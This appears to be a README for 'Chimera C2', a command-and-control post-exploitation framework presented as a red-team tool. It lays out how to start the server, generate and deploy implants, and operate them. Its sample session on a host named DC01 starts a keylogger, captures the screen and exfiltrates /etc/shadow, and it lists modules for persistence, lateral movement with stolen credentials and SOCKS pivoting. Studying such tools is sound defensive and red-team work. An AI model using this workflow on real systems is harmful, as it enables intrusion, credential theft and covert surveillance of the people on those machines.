# 🧬 Chimera C2 — Multi-Transport Command & Control

> *Post-exploitation framework with encrypted comms, modular implants, and operator dashboard*

Chimera is a full-featured C2 framework combining a server-side operator console with cross-platform implants. It supports multiple transport channels, encrypted communications, and a modular post-exploitation toolkit.

**Ideal for:** Red team operations, adversary simulation, post-exploitation assessments.

---

## Architecture

```
┌──────────────┐     ┌──────────────────────┐     ┌──────────────┐
│  Operator     │────▶│  Chimera Server       │◀────│  Implant      │
│  Console      │◀────│  (Listener + Tasks)   │────▶│  (Target)     │
└──────────────┘     └──────────────────────┘     └──────────────┘
                             │
                     ┌───────┴───────┐
                     │               │
                HTTPS:8443     DoH:8444    WebSocket:8445
```

---

## Features

| Component | Capabilities |
|-----------|-------------|
| **Server** | Multi-listener (HTTPS, DNS-over-HTTPS, WebSocket), task queue, session management, interactive operator console |
| **Implant** | Python/PowerShell/Bash generators, encrypted beaconing, command execution, module system |
| **Keylogger Module** | Start/stop/dump keystroke capture on target |
| **Screenshot Module** | Remote screen capture with auto-exfiltration |
| **Exfil Module** | Pull files from target through encrypted channel |
| **Persistence Module** | Registry (Windows) / crontab (Linux) persistence |
| **Lateral Movement Module** | Deploy implants to adjacent hosts |
| **SOCKS Proxy Module** | Route traffic through compromised host |
| **Info Module** | Detailed session reconnaissance |

---

## Quick Start

### 1. Start the Server

```bash
# Clone or download
git clone https://github.com/Adam-ZS/chimera
cd chimera

# Start C2 server
python3 chimera.py server --host 0.0.0.0 --port 8443

# With custom encryption key
python3 chimera.py server --host 0.0.0.0 --port 8443 --key "MyS3cr3tK3y!"

# Custom data directory
python3 chimera.py server --host 0.0.0.0 --port 8443 --data-dir /opt/chimera_data
```

### 2. Generate an Implant

From the operator console:
```
chimera ❯ generate

═══ Generate Implant ═══
1) Python (Linux/macOS/Windows)
2) PowerShell (Windows only)
3) Bash (Linux/macOS)

Select type [1]: 1
LHOST [0.0.0.0]: 192.168.1.100
LPORT [8443]: 8443
Transport [https]: https
Beacon interval (s) [10]: 5

✔ Implant saved: chimera_data/payload_chimera_https.py
```

Or command-line:
```bash
# Start server in generate-only mode
python3 chimera.py generate --host 192.168.1.100 --port 8443 --key "K3y!"
```

### 3. Deploy & Interact

Deploy the generated implant on the target:
```bash
# Python implant (Linux/macOS/Windows)
python3 payload_chimera_https.py
```

Back in the operator console:
```
chimera ❯ sessions

═══ Sessions (1) ═══
ID                  Hostname                IP                   Last Seen
───────────────────────────────────────────────────────────────────────────
a1b2c3d4            DC01                    192.168.1.10         2026-06-11 21:30

chimera ❯ use a1b2c3d4

═══ Interacting with a1b2c3d4 ═══
Target: DC01 @ 192.168.1.10
OS: linux
User: root
Elevation: True
Available modules: shell, keylog, screenshot, exfil, persist, lateral, info, kill, socks

DC01 ❯ whoami
[*] Running: whoami
[+] stdout: root

DC01 ❯ keylog start
[+] Keylogger started on a1b2c3d4

DC01 ❯ screenshot
[+] Capturing screenshot on a1b2c3d4...
[+] Saved: chimera_data/exfil/a1b2c3d4_screen_1700000000.png

DC01 ❯ exfil /etc/shadow
[+] Exfiltrating /etc/shadow from a1b2c3d4...
[+] Saved: chimera_data/exfil/shadow

DC01 ❯ info
Session: a1b2c3d4
hostname: DC01
user: root
os: linux
pid: 1234
elevated: True
ip: 192.168.1.10

DC01 ❯ back
chimera ❯
```

---

## Implant Types

| Type | Platform | Requirements | Persistence Method |
|------|----------|-------------|-------------------|
| **Python** | Linux, macOS, Windows | Python 3.6+ | crontab / registry / launchd |
| **PowerShell** | Windows | PowerShell 5.0+ | Scheduled task / registry |
| **Bash** | Linux, macOS | bash, curl | crontab / systemd |

---

## Encryption

All C2 traffic is XOR-encrypted and base64-encoded. The server generates a 32-character random key on startup. Implants must use the same key to communicate.

```
plaintext → XOR(key) → base64 → transport → base64 → XOR(key) → plaintext
```

For production deployments, replace with AES-GCM (see `aes_branch`).

---

## Console Commands

| Command | Description |
|---------|-------------|
| `sessions` | List active implant sessions |
| `use <id>` | Interact with a session |
| `listeners` | Show active listener status |
| `generate` | Generate implant payload |
| `key` | Display encryption key |
| `clear` | Clear screen |
| `exit/quit` | Shutdown server |

### Session Commands

| Command | Description |
|---------|-------------|
| `shell <cmd>` | Execute system command |
| `keylog start/dump/stop` | Keystroke capture |
| `screenshot` | Remote screen capture |
| `exfil <remote> [local]` | File exfiltration |
| `lateral <target> <user> <pass>` | Lateral movement |
| `socks [port]` | SOCKS proxy |
| `persist [method]` | Install persistence |
| `info` | Session information |
| `kill` | Terminate implant |
| `back` | Return to main console |

---

## Requirements

- Python 3.6+
- Standard library only (server mode)
- No external dependencies

---

## OPSEC

- All traffic routed through encrypted transport
- Implants beacon at configurable intervals
- No persistent files written by default on target
- Kill switch on server command
- SOCKS proxy through compromised host

---

## License

MIT

---

## Author

**Adam-ZS** — Wraithe & Chimera developer
